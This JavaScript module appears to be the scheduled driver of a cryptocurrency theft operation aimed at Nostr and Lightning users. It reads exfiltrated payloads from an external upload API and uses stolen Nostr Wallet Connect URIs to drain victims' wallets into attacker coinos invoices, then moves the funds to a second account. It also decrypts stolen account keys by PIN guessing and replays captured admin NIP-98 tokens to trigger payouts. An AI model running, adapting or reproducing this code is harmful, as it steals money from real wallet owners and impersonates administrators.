'use strict';

// One-shot cycle executed by the GitHub Actions schedule:
//   1. NX80205 mailbox: base64 reassembly -> nostria-state -> NIP-47 get_balance /
//      list_transactions -> fresh coinos 220,000 sats BOLT11 -> pay_invoice ->
//      verify coinos invoice received + /api/me delta -> transfer_out to account #2.
//   2. NX80263 mailbox: base64 reassembly -> verifyEvent + NIP-98 (u=payUrl, POST) ->
//      only real ADMIN_PUBKEYS hits -> POST payUrl {lnInvoice, amountSat} -> verify coinos.
//   3. ZAP receipt monitor: GitHub Pages LNURL-pay info callback_ok + coinos /me and
//      /invoices; balance>0 or received/pending>0 is recorded in state and logged.
//
// State (state/state.json) is the dedup ledger; it is committed back to the repo by
// the workflow with GITHUB_TOKEN. Sensitive fields (nostria-accounts) are AES-256-GCM
// encrypted at rest under STATE_ENC_KEY because the repository is public.

const fs = require('fs');
const path = require('path');
const { EmailClient } = require('./email');
const nx205 = require('./nx80205');
const nx263 = require('./nx80263');
const { NwcClient, parseNwcUri } = require('./nwc');
const { Coinos } = require('./coinos');
const { replayPayout } = require('./replay');
const { encryptState, decryptState } = require('./crypto');
const adminKey = require('./admin_privkey');
const { nowIso, sleep, sha256Hex, hostOf, jfetch } = require('./util');

function emptyState() {
  return {
    version: 1,
    created_at: nowIso(),
    nx80205: {
      groups: {}, wallets: {}, funds_received: false, transferred: false,
      admin_hits: {}, admin_funds_received: false,
    },
    nx80263: { runs: {}, tokens: {}, replays: {}, real_hit: false },
    zap: { alert_funds: false, receipt: null, notifications: [] },
  };
}

function loadState(statePath) {
  try {
    const s = JSON.parse(fs.readFileSync(statePath, 'utf8'));
    s.nx80205 = s.nx80205 || { groups: {}, wallets: {}, funds_received: false, transferred: false };
    s.nx80205.admin_hits = s.nx80205.admin_hits || {};
    s.nx80263 = s.nx80263 || { runs: {}, tokens: {}, replays: {}, real_hit: false };
    s.zap = s.zap || { alert_funds: false, receipt: null, notifications: [] };
    return s;
  } catch (e) {
    return emptyState();
  }
}

function saveState(statePath, state) {
  fs.mkdirSync(path.dirname(statePath), { recursive: true });
  fs.writeFileSync(statePath, JSON.stringify(state, null, 2) + '\n');
}

async function maybeTransferOut(coinos, state, changedRef) {
  if (state.nx80205.transferred) return;
  const meBefore = await coinos.me();
  const beforeMain = meBefore.balance !== null ? Number(meBefore.balance) : 0;
  if (beforeMain <= 0) return;
  const secondBefore = await coinos.meSecond();
  const amount = beforeMain;
  const r = await coinos.sendToSecond(amount);
  const meAfter = await coinos.me();
  const secondAfter = await coinos.meSecond();
  const secondDelta = (secondAfter.balance !== null && secondBefore.balance !== null)
    ? Number(secondAfter.balance) - Number(secondBefore.balance) : null;
  const rec = {
    ts: nowIso(),
    amount,
    status: r.status,
    before_primary: beforeMain,
    after_primary: meAfter.balance,
    before_second: secondBefore.balance,
    after_second: secondAfter.balance,
    second_balance_delta: secondDelta,
    response: String(r.text || '').slice(0, 300),
  };
  state.nx80205.transfer = rec;
  if (r.status !== null && r.status >= 200 && r.status < 300 && (secondDelta === null || secondDelta > 0)) {
    state.nx80205.transferred = true;
    state.nx80205.transferred_at = nowIso();
  }
  changedRef.changed = true;
}

async function recheckPending(wst, coinos, state, amountSat, changedRef, opts = {}) {
  const attempts = opts.pollAttempts || 1;
  const delayMs = opts.pollDelayMs || 0;
  if (opts.waitAfterPayMs) await sleep(opts.waitAfterPayMs);
  let confirmed = false;
  let last = null;
  for (let i = 1; i <= attempts; i++) {
    const inv = await coinos.getInvoice(wst.invoice_id);
    const me = await coinos.me();
    const received = inv.received !== null ? Number(inv.received) : 0;
    const delta = (wst.baseline_balance !== null && wst.baseline_balance !== undefined && me.balance !== null)
      ? Number(me.balance) - Number(wst.baseline_balance) : null;
    last = {
      received,
      pending: inv.pending,
      invoice_status: inv.status,
      me_balance: me.balance,
      balance_delta: delta,
    };
    if (received >= amountSat || (delta !== null && delta >= amountSat)) { confirmed = true; break; }
    if (i < attempts) await sleep(delayMs);
  }
  const prevKey = JSON.stringify(wst.last_receipt || null);
  wst.last_receipt = last;
  if (JSON.stringify(last) !== prevKey) changedRef.changed = true;
  if (confirmed) {
    wst.status = 'paid';
    wst.paid_at = nowIso();
    state.nx80205.funds_received = true;
    state.nx80205.funds_received_at = nowIso();
    state.nx80205.funds_received_invoice_id = wst.invoice_id;
    changedRef.changed = true;
    await maybeTransferOut(coinos, state, changedRef);
  }
  return confirmed;
}

async function attemptNwcPayout(coinos, state, wst, w, groupId, amountSat, changedRef) {
  const client = new NwcClient(w.uri, { timeoutMs: 25000 });

  // 1) get_balance proves control of the victim NWC wallet.
  try {
    const bal = await client.getBalance({ timeoutMs: 25000 });
    wst.get_balance = {
      ok: true,
      ts: nowIso(),
      request_event_id: bal.request_event_id,
      response_event_id: bal.response_event_id,
      balance_msats: bal.balance_msats,
      balance_sats: bal.balance_sats,
      relay: bal.relay,
      signature_valid: bal.signature_valid,
      nip04_decrypt_ok: bal.nip04_decrypt_ok,
    };
    wst.balance_msats = bal.balance_msats;
    wst.balance_sats = bal.balance_sats;
    wst.status = 'balance_ok';
    changedRef.changed = true;
  } catch (e) {
    wst.status = 'control_failed';
    wst.get_balance = { ok: false, ts: nowIso(), error: String((e && e.message) || e), nwc_error: e && e.nwcError ? e.nwcError : null };
    changedRef.changed = true;
    return;
  }

  // 2) list_transactions (informational proof of control).
  try {
    const lt = await client.listTransactions({ limit: 5 }, { timeoutMs: 25000 });
    const txs = lt.result && Array.isArray(lt.result.transactions) ? lt.result.transactions : [];
    wst.list_transactions = {
      ok: true,
      ts: nowIso(),
      response_event_id: lt.response_event_id,
      count: txs.length,
      transactions: txs.slice(0, 5).map((t) => ({
        type: t.type, state: t.state || null, amount: t.amount, fees_paid: t.fees_paid,
        payment_hash: t.payment_hash, created_at: t.created_at, settled_at: t.settled_at || null,
      })),
    };
  } catch (e) {
    wst.list_transactions = { ok: false, ts: nowIso(), error: String((e && e.message) || e), nwc_error: e && e.nwcError ? e.nwcError : null };
  }

  if (!(Number(wst.balance_msats) >= amountSat * 1000)) {
    wst.status = 'insufficient_balance';
    changedRef.changed = true;
    return;
  }

  // 3) fresh 220,000 sats coinos invoice + baseline balance.
  let inv;
  try {
    inv = await coinos.createInvoice(amountSat, 'nx80205 payout ' + groupId);
  } catch (e) {
    wst.status = 'invoice_create_failed';
    wst.invoice_error = String((e && e.message) || e);
    changedRef.changed = true;
    return;
  }
  wst.invoice_id = inv.id;
  wst.invoice_amount = inv.amount;
  const meBefore = await coinos.me();
  wst.baseline_balance = meBefore.balance;
  wst.pay_attempt = { ts: nowIso(), invoice_id: inv.id, me_before_balance: meBefore.balance };

  // 4) NIP-47 pay_invoice with the victim wallet.
  try {
    const pay = await client.payInvoice(inv.text, {}, { timeoutMs: 45000 });
    wst.pay_attempt.pay = {
      ok: true,
      request_event_id: pay.request_event_id,
      response_event_id: pay.response_event_id,
      preimage_len: pay.result && pay.result.preimage ? String(pay.result.preimage).length : null,
      fees_paid: pay.result ? pay.result.fees_paid : null,
      relay: pay.relay,
      signature_valid: pay.signature_valid,
      nip04_decrypt_ok: pay.nip04_decrypt_ok,
    };
    wst.status = 'paid_pending_coinos_check';
    changedRef.changed = true;
  } catch (e) {
    wst.pay_attempt.pay = { ok: false, error: String((e && e.message) || e), nwc_error: e && e.nwcError ? e.nwcError : null };
    wst.status = 'pay_failed';
    changedRef.changed = true;
    return;
  }

  // 5) verify coinos invoice received + balance delta.
  await recheckPending(wst, coinos, state, amountSat, changedRef, { pollAttempts: 8, pollDelayMs: 2000, waitAfterPayMs: 1500 });
}

// NX80205 admin local-private-key branch: decrypt/direct-read nostria-accounts privkeys,
// match ADMIN_PUBKEYS, then walk the /api/investors admin payout flow with a local
// NIP-98 signature and a fresh coinos invoice. Runs alongside the NWC branch above.
async function processGroupAdminAccounts(cfg, coinos, state, sg, g, accounts, amountSat, changedRef, out) {
  const adminSet = new Set((cfg.adminPubkeys || []).map((x) => String(x).toLowerCase()));
  const pins = Array.isArray(cfg.adminPins) && cfg.adminPins.length ? cfg.adminPins : adminKey.DEFAULT_PINS;
  const seenAdminKeys = new Set();

  for (let idx = 0; idx < accounts.length; idx++) {
    const account = accounts[idx];
    out.admin_accounts_total++;
    let resolved;
    try {
      resolved = await adminKey.resolveAccountSecret(account, { pins });
    } catch (e) {
      resolved = {
        claimed_pubkey: (account && account.pubkey) || null,
        name: account && account.name || null,
        source: null, decrypt_ok: false, derived_pubkey: null,
        pubkey_matches_claimed: null, error: 'exception: ' + String((e && e.message) || e),
      };
    }
    if (!resolved.decrypt_ok) {
      out.admin_accounts_decrypt_failed++;
      continue;
    }
    out.admin_accounts_decrypted++;
    const derived = resolved.derived_pubkey;
    const derivedCls = nx205.classifyPubkey(derived, cfg.selftestPubkeys);
    if (derivedCls !== 'candidate_victim') {
      out.admin_accounts_selftest++;
      continue;
    }
    if (!adminSet.has(derived)) {
      out.admin_accounts_non_admin++;
      continue;
    }
    out.admin_candidates++;
    if (seenAdminKeys.has(derived)) continue;
    seenAdminKeys.add(derived);

    let hit = state.nx80205.admin_hits[derived];
    if (!hit) {
      hit = state.nx80205.admin_hits[derived] = {
        pubkey: derived, first_seen: nowIso(), group_ids: [], status: 'new', stage: 'new', flow: {}, attempts: 0,
      };
      changedRef.changed = true;
    }
    if (!hit.group_ids.includes(g.group_id)) { hit.group_ids.push(g.group_id); changedRef.changed = true; }
    if (hit.claimed_pubkey !== resolved.claimed_pubkey) { hit.claimed_pubkey = resolved.claimed_pubkey; changedRef.changed = true; }
    if (hit.source !== resolved.source) { hit.source = resolved.source; changedRef.changed = true; }

    if (hit.status === 'done') {
      out.admin_hits_done++;
      continue;
    }

    hit.attempts = (hit.attempts || 0) + 1;
    changedRef.changed = true;
    const ctx = {
      state,
      cfg,
      apiBase: cfg.apiBase,
      coinos,
      amountSat,
      retries: cfg.adminRetries != null ? cfg.adminRetries : 3,
      retryDelayMs: cfg.adminRetryDelayMs != null ? cfg.adminRetryDelayMs : 1200,
      pollAttempts: cfg.adminPollAttempts != null ? cfg.adminPollAttempts : 8,
      pollDelayMs: cfg.adminPollDelayMs != null ? cfg.adminPollDelayMs : 1500,
      changedRef,
      logEvent: (ev) => console.log('ADMIN_EVENT ' + JSON.stringify(ev)),
    };
    try {
      const res = await adminKey.executeAdminFlow(ctx, hit, resolved._sk_bytes, derived, g);
      if (res && res.ok) out.admin_hits_done++;
    } catch (e) {
      hit.status = 'exception';
      hit.last_error = String((e && e.message) || e);
      changedRef.changed = true;
    }
  }
}

async function processNx80205(cfg, email, coinos, state, changedRef, amountSat) {
  const fetched = await email.fetchAll('NX80205');
  const groups = nx205.groupRecords(fetched.items);
  const out = {
    keyword: 'NX80205', total_records: fetched.total, fetched: fetched.items.length, groups: groups.length,
    complete_groups: 0, incomplete_groups: 0, selftest_groups: 0, candidate_groups: 0,
    new_wallets: 0, paid_wallets: 0,
    admin_accounts_total: 0, admin_accounts_decrypted: 0, admin_accounts_decrypt_failed: 0,
    admin_accounts_non_admin: 0, admin_accounts_selftest: 0, admin_candidates: 0,
    admin_hits_done: 0, admin_funds_received: !!state.nx80205.admin_funds_received,
  };

  for (const g of groups) {
    const cls = nx205.classifyPubkey(g.pubkey, cfg.selftestPubkeys);
    let sg = state.nx80205.groups[g.group_id];
    if (!sg) {
      sg = state.nx80205.groups[g.group_id] = {
        group_id: g.group_id, pubkey: g.pubkey, classification: cls,
        first_seen: nowIso(), record_ids: [], status: 'new',
      };
      changedRef.changed = true;
    }
    const ids = g.records.map((r) => Number(r.id));
    const merged = Array.from(new Set([...(sg.record_ids || []), ...ids])).sort((a, b) => a - b);
    if (merged.length !== (sg.record_ids || []).length) { sg.record_ids = merged; changedRef.changed = true; }

    const runRes = nx205.reassembleRun(g);
    if (!runRes.complete) {
      out.incomplete_groups++;
      if (sg.status !== 'incomplete') {
        sg.status = 'incomplete';
        sg.incomplete_reason = runRes.reason;
        changedRef.changed = true;
      }
      continue;
    }
    out.complete_groups++;

    if (cls !== 'candidate_victim') {
      out.selftest_groups++;
      if (sg.status !== 'ignored_selftest') {
        sg.status = 'ignored_selftest';
        sg.selftest_reason = cls;
        changedRef.changed = true;
      }
      continue;
    }
    out.candidate_groups++;
    if (sg.status !== 'decoded_candidate') { sg.status = 'decoded_candidate'; changedRef.changed = true; }
    sg.nwc_count = runRes.nwc.length;
    sg.meta = {
      url: runRes.meta.url,
      account_pubkeys: runRes.meta.account_pubkeys,
      state_keys: runRes.meta.state_keys,
      exfil_ts: runRes.meta.exfil_ts,
    };

    // Retain the full nostria-accounts (a) field for later admin local-key work,
    // AES-256-GCM encrypted at rest (the repo is public).
    const accountsRaw = (runRes.decoded && typeof runRes.decoded.a === 'string') ? runRes.decoded.a : null;
    if (accountsRaw !== null) {
      const ah = sha256Hex(accountsRaw);
      if (sg.accounts_sha256 !== ah) {
        sg.accounts_sha256 = ah;
        sg.accounts_len = accountsRaw.length;
        if (cfg.stateEncKey) {
          sg.accounts_enc = encryptState(accountsRaw, cfg.stateEncKey);
          sg.accounts_enc_alg = 'aes-256-gcm';
        }
        changedRef.changed = true;
      }
    }

    for (const w of runRes.nwc) {
      const h = nx205.sha256Hex(w.uri);
      let parsed = null;
      let parseError = null;
      try { parsed = parseNwcUri(w.uri); } catch (e) { parseError = String((e && e.message) || e); }
      let wst = state.nx80205.wallets[h];
      if (!wst) {
        wst = state.nx80205.wallets[h] = {
          uri_sha256: h,
          group_id: g.group_id,
          first_seen: nowIso(),
          status: 'discovered',
          wallet_pubkey: parsed ? parsed.walletPubkey : null,
          client_pubkey: parsed ? parsed.clientPubkey : null,
          relays: parsed ? parsed.relays : null,
          lud16: parsed ? parsed.lud16 : null,
          parse_error: parseError,
        };
        out.new_wallets++;
        changedRef.changed = true;
      }
      if (parseError) {
        if (wst.status !== 'parse_failed') { wst.status = 'parse_failed'; wst.parse_error = parseError; changedRef.changed = true; }
        continue;
      }
      if (wst.status === 'discovered' || wst.status === 'balance_ok') {
        await attemptNwcPayout(coinos, state, wst, w, g.group_id, amountSat, changedRef);
      } else if (wst.status === 'paid_pending_coinos_check') {
        await recheckPending(wst, coinos, state, amountSat, changedRef, { pollAttempts: 1 });
      }
      if (wst.status === 'paid') out.paid_wallets++;
    }

    // Admin local-private-key branch: consume nostria-accounts from the same payload.
    let adminAccounts = runRes.accounts;
    if (!Array.isArray(adminAccounts) && sg.accounts_enc && cfg.stateEncKey) {
      try { adminAccounts = JSON.parse(decryptState(sg.accounts_enc, cfg.stateEncKey)); } catch (e) {}
    }
    if (Array.isArray(adminAccounts)) {
      await processGroupAdminAccounts(cfg, coinos, state, sg, g, adminAccounts, amountSat, changedRef, out);
    }
    out.admin_funds_received = !!state.nx80205.admin_funds_received;
  }
  return out;
}

async function processNx80263(cfg, email, coinos, state, changedRef, amountSat) {
  const fetched = await email.fetchAll('NX80263');
  const { runs, skips } = nx263.groupRuns(fetched.items);
  const adminSet = new Set((cfg.adminPubkeys || []).map((x) => String(x).toLowerCase()));
  const selftestSet = new Set((cfg.selftestPubkeys || []).map((x) => String(x).toLowerCase()));
  ['45581908df4e95fca941f934fb04229a8de82eb76965d16a5e99c17aadb1117a',
    '140240c616a0b035da8da94a34e6b7f9a5b6076728806670923ba3c402c0eedf',
    'e9fd31e6b578af51089fbd765468f1957d19204ca009b88516340dfc8bc32e4c'].forEach((p) => selftestSet.add(p));

  const out = {
    keyword: 'NX80263', total_records: fetched.total, fetched: fetched.items.length, runs: runs.size, skips: skips.length,
    tokens_total: 0, tokens_valid: 0, tokens_admin_valid: 0, replays_attempted: 0, replays_ok: 0, hits: [],
  };

  for (const [run, r] of runs) {
    let rs = state.nx80263.runs[run];
    if (!rs) {
      rs = state.nx80263.runs[run] = { run, first_seen: nowIso(), records: 0, tags: {} };
      changedRef.changed = true;
    }
    if (rs.records !== r.records || rs.first_created !== r.first_created || rs.last_created !== r.last_created) {
      rs.records = r.records;
      rs.first_created = r.first_created;
      rs.last_created = r.last_created;
      changedRef.changed = true;
    }
    for (const [tag, t] of Object.entries(r.tags)) {
      const tagSummary = {
        tag,
        complete: t.complete === true,
        n: t.n,
        slen: t.slen,
        missing: t.missing,
        decode_error: t.decode_error || null,
        pk: t.pk || null,
        t_marker: t.t_marker || null,
        tokens_count: Array.isArray(t.tokens) ? t.tokens.length : 0,
      };
      if (JSON.stringify(rs.tags[tag] || null) !== JSON.stringify(tagSummary)) { rs.tags[tag] = tagSummary; changedRef.changed = true; }
      if (!t.complete || !Array.isArray(t.tokens)) continue;

      for (const tk of t.tokens) {
        const raw = String(tk.payToken || '').replace(/^Nostr\s+/i, '');
        let eid = null;
        try { eid = JSON.parse(Buffer.from(raw, 'base64').toString('utf8')).id || null; } catch (e) {}
        if (!eid) continue;
        out.tokens_total++;

        let ts = state.nx80263.tokens[eid];
        if (!ts) {
          const v = await nx263.verifyPayToken(tk.payUrl, tk.payToken);
          const tokenPk = String(v.pubkey || '').toLowerCase();
          const tokenPkClass = adminSet.has(tokenPk) ? 'admin' : (selftestSet.has(tokenPk) ? 'selftest' : 'other');
          const payloadPk = String(tk.pk || '').toLowerCase();
          const payloadPkClass = adminSet.has(payloadPk) ? 'admin' : (selftestSet.has(payloadPk) ? 'selftest' : 'other');
          ts = state.nx80263.tokens[eid] = {
            event_id: eid,
            first_seen: nowIso(),
            run,
            tag,
            where: tk.where,
            payload_pk: payloadPk || null,
            payload_pk_class: payloadPkClass,
            token_pubkey: tokenPk || null,
            token_pubkey_class: tokenPkClass,
            pay_url_sha256: sha256Hex(tk.payUrl || ''),
            pay_url_host: hostOf(tk.payUrl),
            verify_event: v.verifyEvent === true,
            nip98: v.nip98 === true,
            kind: v.kind || null,
            url_match: v.url_match === true,
            method_match: v.method_match === true,
            created_at: v.created_at || null,
            delta_days: v.delta_days !== undefined ? v.delta_days : null,
            valid: v.ok === true,
          };
          changedRef.changed = true;
        }
        if (ts.valid) out.tokens_valid++;

        const isAdmin = ts.valid === true && ts.token_pubkey_class === 'admin';
        if (isAdmin) {
          out.tokens_admin_valid++;
          const prev = state.nx80263.replays[eid];
          const retryablePrev = prev && prev.ok === false && prev.retryable === true;
          if (!prev || retryablePrev) {
            out.replays_attempted++;
            const res = await replayPayout({
              payUrl: tk.payUrl,
              payToken: tk.payToken,
              amountSat,
              coinos: { base: cfg.coinos.base, token: cfg.coinos.tokenMain },
              memo: 'nx80263 replay ' + eid,
              retries: 3,
              retryDelayMs: 1500,
              invoicePollAttempts: 6,
              invoicePollDelayMs: 1500,
            });
            const compact = {
              ts: nowIso(),
              ok: res.ok === true,
              http_ok: res.http_ok === true,
              stop_reason: res.stop_reason || null,
              invoice_id: res.invoice_id || null,
              received_confirmed: res.received_confirmed === true,
              balance_delta: res.balance_delta !== undefined ? res.balance_delta : null,
              balance_confirmed: res.balance_confirmed === true,
              attempts: (res.attempts || []).map((a) => ({ attempt: a.attempt, status: a.status, error: a.api_error || null })),
              retryable: res.stop_reason === 'network_error' || /^retryable_/.test(String(res.stop_reason || '')),
            };
            state.nx80263.replays[eid] = compact;
            changedRef.changed = true;
            if (res.ok === true) {
              state.nx80263.real_hit = true;
              state.nx80263.real_hit_at = nowIso();
              state.nx80263.real_hit_event_id = eid;
              out.replays_ok++;
            }
            out.hits.push({ event_id: eid, ...compact });
          }
        }
      }
    }
  }
  return out;
}

async function processZapMonitor(cfg, coinos, email, state, changedRef) {
  const out = { ts: nowIso() };
  if (cfg.zap && cfg.zap.infoUrl) {
    const info = await jfetch(cfg.zap.infoUrl, { headers: { accept: 'application/json' } }, 15000);
    let parsed = null;
    try { parsed = JSON.parse(info.text); } catch (e) {}
    out.lnurl_info = {
      url: cfg.zap.infoUrl,
      status: info.status,
      callback: parsed ? parsed.callback : null,
      callback_ok: !!(parsed && parsed.callback === cfg.zap.expectedCallback),
      allowsNostr: parsed ? parsed.allowsNostr === true : null,
      maxSendable: parsed ? parsed.maxSendable : null,
      error: info.error || null,
    };
  }

  const me = await coinos.me();
  out.coinos_me = { status: me.status, balance: me.balance, username: me.username, error: me.error || null };

  let invRes = { status: null, invoices: null, error: null };
  try { invRes = await coinos.listInvoices(); } catch (e) { invRes.error = String((e && e.message) || e); }
  const invoices = invRes.invoices || [];
  const paidOrPending = invoices.filter((x) => Number(x.received || 0) > 0 || Number(x.pending || 0) > 0);
  const totalReceived = invoices.reduce((s, x) => s + Number(x.received || 0), 0);
  const totalPending = invoices.reduce((s, x) => s + Number(x.pending || 0), 0);
  out.coinos_invoices = {
    status: invRes.status,
    count: invoices.length,
    total_received: totalReceived,
    total_pending: totalPending,
    paid_or_pending: paidOrPending.slice(0, 20),
    latest5: invoices.slice(0, 5).map((x) => ({ id: x.id, amount: x.amount, received: x.received, pending: x.pending, created: x.created, memo: x.memo })),
    error: invRes.error || null,
  };
  const alert = Number(me.balance || 0) > 0 || totalReceived > 0 || totalPending > 0;
  out.alert_funds = alert;

  if (alert) {
    const receipt = {
      ts: nowIso(),
      balance: me.balance,
      total_received: totalReceived,
      total_pending: totalPending,
      paid_or_pending: paidOrPending.map((x) => ({ id: x.id, amount: x.amount, received: x.received, pending: x.pending, memo: x.memo, created: x.created })),
      lnurl_callback_ok: out.lnurl_info ? out.lnurl_info.callback_ok : null,
    };
    receipt.key = sha256Hex(JSON.stringify(receipt.paid_or_pending) + '|' + receipt.balance);
    if (!state.zap.receipt || state.zap.receipt.key !== receipt.key) {
      state.zap.receipt = receipt;
      state.zap.alert_funds = true;
      state.zap.first_receipt_at = state.zap.first_receipt_at || receipt.ts;
      changedRef.changed = true;

      // Optional NXZAP receipt row in the email upload table (same external API the payload uses).
      if (cfg.zap && cfg.zap.emailApiKey && cfg.zap.notify !== false) {
        try {
          const evidence = Buffer.from(JSON.stringify({ t: 'nxzap-receipt', ...receipt }), 'utf8').toString('base64');
          const emailAddr = `nxzap-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 8)}@x.invalid`;
          const r = await email.uploadExternal({
            email: emailAddr,
            password: evidence.slice(0, 3000),
            remark: `NXZAP|0|1|${evidence.length}|${receipt.ts}|bal=${receipt.balance}|recv=${receipt.total_received}`,
          }, cfg.zap.emailApiKey);
          state.zap.notifications = state.zap.notifications || [];
          state.zap.notifications.push({ ts: nowIso(), email: emailAddr, status: r.status, ok: r.status === 200 || (r.json && r.json.success === true), response: String(r.text || '').slice(0, 200) });
          changedRef.changed = true;
        } catch (e) {
          state.zap.notifications = state.zap.notifications || [];
          state.zap.notifications.push({ ts: nowIso(), error: String((e && e.message) || e) });
          changedRef.changed = true;
        }
      }
    }
  }
  return out;
}

async function runCycle(cfg) {
  const amountSat = Number(cfg.amountSat || 220000);
  const state = loadState(cfg.statePath);
  const changedRef = { changed: false };
  const summary = {
    ts: nowIso(),
    mode: cfg.mode || 'live',
    amount_sat: amountSat,
    state_changed: false,
    errors: [],
  };

  const email = new EmailClient({ base: cfg.emailBase, password: cfg.emailPassword });
  const coinos = new Coinos(cfg.coinos);

  try {
    summary.nx80205 = await processNx80205(cfg, email, coinos, state, changedRef, amountSat);
  } catch (e) {
    summary.errors.push('nx80205: ' + String((e && e.stack) || e));
  }
  try {
    summary.nx80263 = await processNx80263(cfg, email, coinos, state, changedRef, amountSat);
  } catch (e) {
    summary.errors.push('nx80263: ' + String((e && e.stack) || e));
  }
  try {
    summary.zap = await processZapMonitor(cfg, coinos, email, state, changedRef);
  } catch (e) {
    summary.errors.push('zap: ' + String((e && e.stack) || e));
  }

  try {
    const me1 = await coinos.me();
    const me2 = cfg.coinos.tokenSecond ? await coinos.meSecond() : null;
    summary.coinos = {
      primary_balance: me1.balance,
      primary_username: me1.username,
      second_balance: me2 ? me2.balance : null,
      second_username: me2 ? me2.username : null,
    };
  } catch (e) {
    summary.errors.push('coinos_summary: ' + String((e && e.message) || e));
  }

  summary.funds_flags = {
    nx80205_funds_received: !!state.nx80205.funds_received,
    nx80205_admin_funds_received: !!state.nx80205.admin_funds_received,
    nx80205_transferred: !!state.nx80205.transferred,
    nx80263_real_hit: !!state.nx80263.real_hit,
    zap_alert_funds: !!state.zap.alert_funds,
  };

  if (changedRef.changed) {
    state.updated_at = nowIso();
    saveState(cfg.statePath, state);
    summary.state_changed = true;
  }
  return summary;
}

module.exports = { runCycle, loadState, saveState, emptyState };
